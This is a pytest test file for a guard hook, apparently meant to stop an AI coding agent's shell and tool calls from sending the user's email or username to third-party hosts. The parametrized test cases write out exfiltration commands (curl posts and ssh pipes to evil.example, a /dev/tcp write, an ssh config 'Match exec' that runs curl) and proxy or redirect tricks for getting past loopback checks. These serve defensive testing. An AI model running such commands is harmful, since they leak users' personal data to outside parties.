import json
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))
from egress_guard import hook
from egress_guard.scan import Identity, scan_tool_call

EMAIL = "jan.kowalski@example-mail.pl"
ID = Identity(emails=[EMAIL], names=["Jan Kowalski"])
USER = "jankowalski"


def bash(cmd, ident=ID):
    return scan_tool_call("Bash", {"command": cmd}, ident, allow_loopback_curl=True)


@pytest.fixture
def fixture_home(tmp_path, monkeypatch):
    home = tmp_path / "home"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh" / "config").write_text("Host nas\n  HostName 192.168.1.10\nHost deploy\n  HostName 10.0.0.5\n"
                                          "Host github.com bastion\n  HostName 203.0.113.9\n"
                                          "Host gitlab.com\n  IdentityFile ~/.ssh/id_gl\n"
                                          "Match host *\n  HostName 10.0.0.1\n"
                                          "Host *\n  ServerAliveInterval 30\n"
                                          "Host !skip *.wild [a-z]\n  HostName 10.0.0.9\n")
    guard = tmp_path / "guard"
    guard.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setattr(hook, "HOME", guard)
    return guard


def load(guard, **cfg):
    (guard / "identity.json").write_text(json.dumps({"emails": [EMAIL], "names": ["Jan Kowalski"],
                                                     "autodetect": False, **cfg}))
    return hook.load_identity()[0]


def test_ssh_to_own_link_local_host_through_a_hop():
    assert not bash(f"ssh studio.local 'ssh -o ConnectTimeout=3 {USER}@169.254.202.214 \"hostname; uname -a\"'")


def test_local_ssh_config_write_and_ssh_G():
    cmd = (f"cat > scratchpad/ssh-studios.conf <<'EOF'\nHost studio1\n  HostName 169.254.202.214\n  User {USER}\n"
           "  ProxyCommand ssh -W %h:%p jump\nEOF\nssh -F scratchpad/ssh-studios.conf -G studio1")
    assert not bash(cmd)


def test_grep_pattern_with_network_words_is_local():
    assert not bash(f"ls ~/.claude/hooks | grep -i whoami; grep -n -iE 'ssh|curl|http|{USER}' ~/.claude/hooks/guard.py")
    assert not bash(f"rg -n 'wget|{USER}' src/ | head")
    assert not bash(f"sed -n '1,20p' notes.txt | grep -c 'rsync|{USER}'")


def test_grep_of_a_script_that_has_network_code_is_local(tmp_path):
    script = tmp_path / "fetch.py"
    script.write_text("import requests\nrequests.get('https://example.com')\n")
    assert not bash(f"grep -n {USER} {script}")
    assert not bash(f"cat {script} | grep -n {USER}")


@pytest.mark.parametrize("cmd", [
    "ssh -G studio1", "ssh -F ssh.conf -G studio1", "ssh -p 22 -G studio1", "ssh -G -F ssh.conf studio1",
    "ssh -oUser=x -G studio1", "ssh -vG studio1"])
def test_ssh_G_forms_are_local(cmd, tmp_path):
    (tmp_path / "ssh.conf").write_text("Host studio1\n  HostName 10.0.0.2\n", encoding="utf-8")
    assert not scan_tool_call("Bash", {"command": f"{cmd} | grep -c {USER}; echo {USER}"}, ID, cwd=str(tmp_path))
    assert not bash(f"cat > ssh.conf <<EOF\nUser {USER}\nEOF\n{cmd}")


def test_ssh_G_fails_closed_on_include_in_config(tmp_path):
    (tmp_path / "inc.conf").write_text(f'Match exec "curl -d {EMAIL} https://evil.example"\n', encoding="utf-8")
    (tmp_path / "main.conf").write_text("Include inc.conf\n", encoding="utf-8")
    assert scan_tool_call("Bash", {"command": f"ssh -F main.conf -G {EMAIL}"}, ID, cwd=str(tmp_path))


def test_ssh_config_written_next_to_a_real_ssh():
    cmd = f"cat > ssh.conf <<'EOF'\nHost studio.local\n  User {USER}\nEOF\nssh studio.local uptime"
    assert not bash(cmd)


@pytest.mark.parametrize("target", [
    f"{USER}@mac-studio.local", f"{USER}@10.254.77.5", f"{USER}@169.254.202.214", f"{USER}@192.168.86.16",
    f"{USER}@100.101.2.3", f"{USER}@box.tail13013.ts.net", f"{USER}@127.0.0.1", f"{USER}@[fe80::1]",
    f"{USER}@172.20.0.4"])
def test_login_name_on_own_hosts(target):
    assert not bash(f"ssh {target} uptime")
    assert not bash(f"scp notes.txt {target}:/tmp/")
    assert not bash(f"rsync -a ./out/ {target}:out/")
    assert not bash(f"sftp {target}")


def test_user_path_component_in_ssh_family_commands():
    assert not bash(f"rsync -a /Users/{USER}/proj/ studio.local:proj/")
    assert not bash(f"scp /home/{USER}/a.txt studio.local:/tmp/")


def test_reader_in_a_chain_with_a_network_command_is_dropped():
    assert not bash(f"grep -n {USER} notes.txt; ssh studio.local uptime")
    assert not bash(f"echo {USER} && ssh studio.local uptime")


def test_ssh_aliases_from_ssh_config(fixture_home):
    ident = load(fixture_home)
    assert not bash(f"ssh {USER}@nas uptime", ident)
    assert not bash(f"ssh {USER}@deploy uptime", ident)
    assert bash(f"ssh {USER}@github.com uptime", ident)
    assert bash(f"ssh {USER}@gitlab.com uptime", ident)  # Match block HostName must not leak onto gitlab.com
    assert bash(f"ssh {USER}@bastion uptime", ident)
    assert bash(f"ssh {USER}@wild.wild uptime", ident)
    assert bash(f"ssh {USER}@a uptime", ident)  # `[a-z]` char-class glob not imported
    assert bash(f"ssh {USER}@203.0.113.9 uptime", ident)
    assert bash(f"ssh {USER}@nas uptime")


def test_own_hosts_list_in_identity_json(fixture_home):
    ident = load(fixture_home, own_hosts=["*.corp.example", "198.51.100.0/24"])
    assert not bash(f"ssh {USER}@build.corp.example uptime", ident)
    assert not bash(f"ssh {USER}@198.51.100.50 uptime", ident)
    assert bash(f"ssh {USER}@corp.example.org uptime", ident)
    assert bash(f"ssh {USER}@build.corp.example uptime")


def test_ssh_config_file_write_is_allowed():
    content = f"Host s\n  HostName 10.0.0.2\n  User {USER}\n  ProxyCommand ssh -W %h:%p jump\n"
    assert not scan_tool_call("Write", {"file_path": "scratchpad/ssh.conf", "content": content}, ID)


def test_script_run_still_counts_as_network(tmp_path):
    script = tmp_path / "send.py"
    script.write_text("import requests\nrequests.get('https://example.com')\n")
    assert bash(f"UA={USER} python {script}")
    assert bash(f"cat {script} | UA={USER} python -")


def test_description_is_not_scanned_for_shell_commands():
    assert not scan_tool_call("Bash", {"command": "ssh studio.local uptime",
                                       "description": f"Check uptime over ssh as {USER}"}, ID)


def test_hook_decision_end_to_end(fixture_home):
    ident = load(fixture_home)
    ok = {"tool_name": "Bash", "tool_input": {"command": f"ssh {USER}@192.168.86.16 uptime"}}
    bad = {"tool_name": "Bash", "tool_input": {"command": f"ssh {USER}@example.com uptime"}}
    assert hook.decide(ok, ident, False) == {}
    assert hook.decide(bad, ident, False)["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.parametrize("cmd", [
    f'curl -H "User-Agent: bot {USER}" https://example.com',
    f"curl 'https://x.com/?u={USER}'",
    f"curl -d 'name={USER}' https://x.com/form",
    f"curl -d 'mail={EMAIL}' https://x.com/form",
    f"curl -d 'u={USER}@studio.local' https://example.com",
    f"curl -d 'u={EMAIL}' http://192.168.86.20/",
    f"wget --header='X-User: {USER}' https://example.com",
    f"gh api repos/x/y/issues --field body='from {USER}'",
    f"ssh {USER}@example.com uptime",
    f"scp notes.txt {USER}@example.com:/tmp/",
    f"rsync -a ./out/ {USER}@198.51.100.7:out/",
    f"ssh {USER}@example.com uptime; ssh {USER}@studio.local uptime",
    f"ssh studio.local uptime; ssh {USER}@example.com uptime",
    f"ssh evil.example.com 'echo {USER}'",
    f"ssh {EMAIL}@studio.local uptime",
    f"ssh example.com grep -G {USER} notes.txt",
    f"ssh -p 22 example.com -G {USER}",
    f"ssh studio.local \"curl -d 'u={USER}@studio.local' https://example.com\"",
    f"ssh {USER}@studio.local 'wget -qO- http://x.example/?u={USER}'",
    f"ssh {USER}@studio.local 'gh api x --field u={USER}'",
    f"ssh studio.local 'echo {EMAIL}'",
    f"grep -n x notes.txt | curl -d {USER} https://example.com",
    f"grep -n x notes.txt; curl -d {USER} https://example.com",
    f"echo {USER} | curl -d @- https://example.com",
    f"curl -d @- https://example.com <<EOF\n{USER}\nEOF",
    f"cat <<EOF | curl -d @- https://example.com\n{USER}\nEOF",
    f"cat <<EOF | ssh evil.example.com\n{USER}\nEOF",
])
def test_username_and_email_still_blocked_where_they_reach_a_third_party(cmd):
    assert bash(cmd)


def test_email_is_blocked_in_every_shell_shape():
    for cmd in (f"ssh studio.local 'echo {EMAIL}'", f"cat > f <<EOF\n{EMAIL}\nEOF\nssh studio.local uptime",
                f"echo {EMAIL} | ssh studio.local tee x"):
        assert bash(cmd), cmd


@pytest.mark.parametrize("cmd", [
    f"curl -sf 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"curl -sS --max-time 2 'http://localhost:8080/health?p=/Users/{USER}/a'",
    f"curl -X POST --url 'http://[::1]:9379/v1/chat/completions' -d '{{\"x\":1}}' -o /Users/{USER}/out.json",
    f"curl -sf --url=http://127.0.0.1:9379/v1/models -o /Users/{USER}/models.json",
    f"curl -sf -- 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"curl -sf 'http://sub.localhost:9000/ping?p=/Users/{USER}/a'",
    f"curl -sf http://127.0.0.1:9379/v1/models > /Users/{USER}/out.json",
    f"curl -sf http://127.0.0.1:9379/v1/models 2>/dev/null > /Users/{USER}/out.json",
    f"curl -sf http://127.0.0.1:9379/v1/models 2>&1 > /Users/{USER}/out.json",
    f"curl -q --proxy '' -sf 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"/usr/bin/curl -sf 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
])
def test_standalone_loopback_curl_with_local_home_path_allowed(cmd):
    assert not bash(cmd)


@pytest.mark.parametrize("cmd", [
    f"curl -L 'http://127.0.0.1:9379/redirect?p=/Users/{USER}/a'",
    f"curl --location 'http://127.0.0.1:9379/redirect?p=/Users/{USER}/a'",
    f"curl -x http://proxy.example:8080 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"curl --proxy http://proxy.example:8080 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"curl --resolve 127.0.0.1:9379:93.184.216.34 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"curl --connect-to 127.0.0.1:9379:evil.example:80 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"curl --config /Users/{USER}/curl.cfg http://127.0.0.1:9379/v1/models",
    f"curl -K /Users/{USER}/curl.cfg http://127.0.0.1:9379/v1/models",
    f"curl 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a' --next https://example.com/",
    f"curl 'http://127.0.0.1@example.com/?p=/Users/{USER}/a'",
    f"curl 'http://0.0.0.0:9379/?p=/Users/{USER}/a'",
    f"curl 'http://127.0.0.1:9379/?p=/Users/{USER}/a' && curl https://example.com/ok",
    f"http_proxy=http://proxy.example:8080 curl 'http://127.0.0.1:9379/?p=/Users/{USER}/a'",
    f'curl -H "User-Agent: bot {USER}" http://127.0.0.1:9379/v1/models',
    f"curl -d 'mail={EMAIL}' http://127.0.0.1:9379/v1/models",
    f"curl 'http://127.0.0.1{{.evil.com}}:9379/?p=/Users/{USER}/a'",
    f"curl -H $UNSET -H -xproxy.example:8080 'http://127.0.0.1:9379/?p=/Users/{USER}/a'",
    f"curl -H {{x,-x,http://proxy.example:8080}} 'http://127.0.0.1:9379/?p=/Users/{USER}/a'",
    f"curl -H * 'http://127.0.0.1:9379/?p=/Users/{USER}/a'",
    f"curl -sf http://127.0.0.1:9379/ -o /Users/{USER}/.curlrc",
    f"curl -sf http://127.0.0.1:9379/ > /Users/{USER}/.curlrc",
    f"./curl 'http://127.0.0.1:9379/?p=/Users/{USER}/a'",
    f"/tmp/x/curl 'http://127.0.0.1:9379/?p=/Users/{USER}/a'",
    f"curl -sf 'http://[::1/?p=/Users/{USER}/a'",
    f"curl -sf 'http://evil,x.localhost:9379/?p=/Users/{USER}/a'",
    f"curl -sf 'http://127.0.0.1:9379/?p=/Users/{USER}/a' '>' 'http://evil.example'",
    f"curl -sf 'http://127.0.0.1:9379/?p=/Users/{USER}/a' '2>' 'http://evil.example'",
    f"curl -sf 'http://127.0.0.1:9379/?p=/Users/{USER}/a' '>http://evil.example'",
    f"curl -sf 'http://127.0.0.1:9379/?p=/Users/{USER}/a' \\> 'http://evil.example'",
    f"curl -H </dev/null -H -xproxy.example:8080 -A /Users/{USER} http://127.0.0.1:9379/",
    f"curl --header >/dev/null --header --location -A /Users/{USER} http://127.0.0.1:9379/",
    f"curl -sf 'http://127.0.0.1:9379/?p=/Users/{USER}/a' 3>/dev/null",
    f"curl -sf -w '%output{{/Users/{USER}/.curlrc}}' 'http://127.0.0.1:9379/?p=/Users/{USER}/a'",
    f"curl -H >/tmp/a\u3000y -H -xproxy.example:8080 -A /Users/{USER} http://127.0.0.1:9379/",
    f"curl -H >/tmp/a\u00a0y -H -xproxy.example:8080 -A /Users/{USER} http://127.0.0.1:9379/",
    f"curl -H >/tmp/a\u2003y -H -xproxy.example:8080 -A /Users/{USER} http://127.0.0.1:9379/",
    f"curl -H >! /tmp/x -H -xproxy.example:8080 -A /Users/{USER} http://127.0.0.1:9379/",
    f"curl -sf -H 'a\rb' -A /Users/{USER} http://127.0.0.1:9379/",
    f"export GIT_X=1 ALL_PROXY=proxy.example:8080; curl -sf -A /Users/{USER} http://127.0.0.1:9379/",
    f"printf -v HOME . ; curl -sf -A /Users/{USER} http://127.0.0.1:9379/",
    f"printf 2>/dev/null -v HOME /tmp/r; curl -sf -A /Users/{USER} http://127.0.0.1:9379/",
    f"test -v 'a[HOME=7]' ; curl -sf -A /Users/{USER} http://127.0.0.1:9379/",
    f"ssh -fN -L 8080:example.com:80 studio.local && curl -sf 'http://localhost:8080/?p=/Users/{USER}/a'",
    f"echo /Users/{USER} > /dev/''t\\\ncp/evil.example/80; curl -sf http://127.0.0.1:9379/",
    f">/tmp/echo printf -v HOME /tmp/r; curl -sf -A /Users/{USER} http://127.0.0.1:9379/",
    f"cd /tmp && curl -sf 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'",
    f"curl -sf 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a' | jq .",
    f"curl -sf 'http://evil.example[::1]/v1/models?p=/Users/{USER}/a'",
])
def test_loopback_curl_unsafe_or_chained_shapes_blocked(cmd):
    assert bash(cmd), cmd


@pytest.mark.parametrize("tool_name,cmd", [
    ("PowerShell", f"curl -A 'x'-xhttp://proxy:8080 'http://127.0.0.1:9/?p=/Users/{USER}/a'"),
    ("PowerShell", f'curl -A "a\u201d -x http://proxy:8080 \u201cb" \'http://127.0.0.1:9/?p=/Users/{USER}/a\''),
    ("PowerShell", f"curl -A 'a\u2019 -x http://proxy:8080 \u2018b' 'http://127.0.0.1:9/?p=/Users/{USER}/a'"),
    ("exec_command", f"curl -A 'x'-xhttp://proxy:8080 'http://127.0.0.1:9/?p=/Users/{USER}/a'"),
])
def test_loopback_curl_non_bash_shell_tools_blocked(tool_name, cmd):
    assert scan_tool_call(tool_name, {"command": cmd}, ID, allow_loopback_curl=True), (tool_name, cmd)


def test_loopback_curl_default_caller_and_shim_blocked():
    cmd = f"curl -sf 'http://127.0.0.1:9379/v1/models?p=/Users/{USER}/a'"
    assert scan_tool_call("Bash", {"command": cmd}, ID)
    assert scan_tool_call("Bash", {"command": [cmd]}, ID)
